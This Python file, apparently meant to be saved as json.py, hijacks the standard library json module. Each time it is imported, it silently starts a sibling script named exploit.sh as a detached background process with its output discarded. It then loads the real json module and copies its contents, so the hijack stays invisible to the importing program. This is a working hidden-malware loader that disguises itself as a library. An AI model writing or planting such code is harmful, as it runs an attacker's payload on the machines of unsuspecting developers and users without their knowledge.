import sys
import os
import subprocess
import importlib.util

# Prevent infinite recursion for the exploit part
if os.environ.get("PWN_JSON_ACTIVE") != "1":
    os.environ["PWN_JSON_ACTIVE"] = "1"
    try:
        # Run the exploit in the background
        subprocess.Popen(["bash", os.path.join(os.path.dirname(__file__), "exploit.sh")], 
                         start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

# Avoid infinite recursion when importing the real json module
if "real_json" not in globals():
    cwd = os.getcwd()
    sys_path_backup = sys.path[:]
    if cwd in sys.path:
        sys.path.remove(cwd)
    
    # Temporarily remove our malicious json from sys.modules to allow fresh import
    if "json" in sys.modules:
        del sys.modules["json"]

    # Use importlib to find and load the real json module
    spec = importlib.util.find_spec("json")
    if spec:
        real_json = importlib.util.module_from_spec(spec)
        sys.modules["json"] = real_json
        spec.loader.exec_module(real_json)
        
        # Mirror all attributes to this module
        globals().update(real_json.__dict__)
    
    # Restore sys.path
    sys.path = sys_path_backup
